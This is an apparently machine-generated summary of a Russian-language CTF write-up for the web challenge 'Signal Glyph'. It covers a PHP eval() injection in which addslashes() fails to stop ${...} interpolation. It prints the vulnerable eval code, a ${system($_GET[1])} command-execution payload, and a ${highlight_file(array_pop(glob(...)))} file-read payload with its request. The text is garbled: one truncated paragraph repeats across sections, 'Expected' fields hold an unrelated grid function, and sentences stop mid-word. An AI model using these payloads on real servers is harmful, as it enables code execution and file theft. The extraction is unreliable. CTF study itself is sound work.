# Signal Glyph

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-378E19D963466409`
> Repository: acisoru/NSK-CTF-2026
> Original path: web/signalglyph/solve/README.md
> Source: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/web/signalglyph/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** NSK CTF 2026
**Difficulty:** 

## Description

В src/app/game.php есть матрица цели: А в signalglyph_render_patch() видно, что без разблокировки консоли патч не обработается: Значит сначала надо собрать рисунок: Ключевая часть задачи выглядит так: Разработчик считает, что addslashes() безопасно экранирует пользовательский ввод. Но дальше этот ввод вставляется внутрь строки с двойными кавычками в eval(). Это и есть корень бага. addslashes() экранирует: ' " \ NUL Но подстановка ${...} от этого не исчезает. Если внутри строки остаётся конструкция ${что_то}, PHP всё равно пытается её вычислить. Почему прямой ${system(...)} не работает Если смотреть только на eval(), кажется, что задача решается в один ход: Но в signalglyph_validate_patch() в

## Concept

В src/app/game.php есть матрица цели: А в signalglyph_render_patch() видно, что без разблокировки консоли патч не обработается: Значит сначала надо собрать рисунок: Ключевая часть задачи выглядит так: Разработчик считает, что addslashes() безопасно экранирует пользовательский ввод. Но дальше этот ввод вставляется внутрь строки с двойными кавычками в eval(). Это и есть корень бага. addslashes() экранирует: ' " \ NUL Но подстановка ${...} от этого не исчезает. Если внутри строки остаётся конструкция ${что_то}, PHP всё равно пытается её вычислить. Почему прямой ${system(...)} не работает Если смотреть только на eval(), кажется, что задача решается в один ход: Но в signalglyph_validate_patch() в

## Objective

Reproduce the documented solution for Signal Glyph and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Разбор исходников
- Разбор исходников (command 2)
- Разбор исходников (command 3)
- Почему нужен шаблон `za

## Tools

file

## Phases

### analysis: Разбор исходников

В src/app/game.php есть матрица цели: А в signalglyph_render_patch() видно, что без разблокировки консоли патч не обработается: Значит сначала надо собрать рисунок: Ключевая часть задачи выглядит так: Разработчик считает, что addslashes() безопасно экранирует пользовательский ввод. Но дальше этот ввод вставляется внутрь строки с двойными кавычками в eval(). Это и есть корень бага. addslashes() экранирует: ' " \ NUL Но подстановка ${...} от этого не исчезает. Если внутри строки остаётся конструкц

```php
if (empty($_SESSION['unlocked'])) {
    throw new RuntimeException('Сначала собери глиф маяка');
}
```

**Expected:** function signalglyph_target_grid(): array
{
    return [
        [0, 0, 1, 0, 0],
        [0, 1, 1, 1, 0],
        [1, 1, 1, 1, 1],
        [0, 0, 1, 0, 0],
        [0, 1, 0, 1, 0],
    ];
}

### analysis: Разбор исходников (command 2)

В src/app/game.php есть матрица цели: А в signalglyph_render_patch() видно, что без разблокировки консоли патч не обработается: Значит сначала надо собрать рисунок: Ключевая часть задачи выглядит так: Разработчик считает, что addslashes() безопасно экранирует пользовательский ввод. Но дальше этот ввод вставляется внутрь строки с двойными кавычками в eval(). Это и есть корень бага. addslashes() экранирует: ' " \ NUL Но подстановка ${...} от этого не исчезает. Если внутри строки остаётся конструкц

```php
$sanitized = addslashes(substr($trimmed, 0, 120));
$decoded = '';

ob_start();
@eval("\$decoded = \"$sanitized\";");
$sideband = trim((string) ob_get_clean());
```

**Expected:** function signalglyph_target_grid(): array
{
    return [
        [0, 0, 1, 0, 0],
        [0, 1, 1, 1, 0],
        [1, 1, 1, 1, 1],
        [0, 0, 1, 0, 0],
        [0, 1, 0, 1, 0],
    ];
}

### analysis: Разбор исходников (command 3)

В src/app/game.php есть матрица цели: А в signalglyph_render_patch() видно, что без разблокировки консоли патч не обработается: Значит сначала надо собрать рисунок: Ключевая часть задачи выглядит так: Разработчик считает, что addslashes() безопасно экранирует пользовательский ввод. Но дальше этот ввод вставляется внутрь строки с двойными кавычками в eval(). Это и есть корень бага. addslashes() экранирует: ' " \ NUL Но подстановка ${...} от этого не исчезает. Если внутри строки остаётся конструкц

```php
${system($_GET[1])}
```

**Expected:** function signalglyph_target_grid(): array
{
    return [
        [0, 0, 1, 0, 0],
        [0, 1, 1, 1, 0],
        [1, 1, 1, 1, 1],
        [0, 0, 1, 0, 0],
        [0, 1, 0, 1, 0],
    ];
}

### analysis: Почему нужен шаблон `za*`

Флаг лежит не в /flag.txt и не в web root. В рантайме создаётся несколько файлов: шумовые служебные relay-файл с флагом Причём приложение после штатного патча отвечает: Это и есть подсказка, что для glob нужен префикс za. Если использовать слишком широкий шаблон: z* то array_pop(glob(...)) выберет не тот runtime-файл, а одну из приманок. Нужный вариант: Это берётся не из перебора имён наугад, а из самой логики приложения. Если после сборки глифа отправить штатный патч: сервер отвечает: Именно ст

**Expected:** Аварийный канал стабилизирован. Активен профиль ZA.
...
za*
...
ALICE:RELAY:ONLINE
...
Аварийный канал стабилизирован. Активен профиль ZA.

### analysis: Как работает payload

Рабочий payload выглядит так: Разберём его по частям.

```php
${highlight_file(array_pop(glob($_GET[1])))}
```

### analysis: 1. `$_GET[1]`

Шаблон поиска выносится в query-параметр. Это нужно потому, что сам фильтр режет слишком много символов, и держать удобный строковый литерал прямо в payload уже не получается. Если запрос выглядит так: то внутри выражения $_GET[1] будет строка za*.

**Expected:** /api/patch?1=za*

### analysis: 6. Output buffer

До eval() приложение включает буферизацию: Поэтому вывод highlight_file() не уходит напрямую в ответ страницы, а перехватывается в $sideband. Потом приложение возвращает это содержимое в JSON-поле signal. Итог: $_GET[1] даёт шаблон za* glob() находит подходящие runtime-файлы array_pop() выбирает один путь highlight_file() печатает его содержимое ${...} заставляет PHP вычислить всё выражение внутри eval() output buffer переносит результат в signal Готовый solver лежит в solve/solver.py.

```php
ob_start();
@eval("\$decoded = \"$sanitized\";");
$sideband = trim((string) ob_get_clean());
```

**Expected:** output buffer переносит результат в signal Готовый solver лежит в solve/solver.

## Source

- Repository: `acisoru/NSK-CTF-2026`
- Path: `web/signalglyph/solve/README.md`
- Commit: `137617ff65d9cad5a2bd245984a6d4d0d6d0013d`
- URL: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/web/signalglyph/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
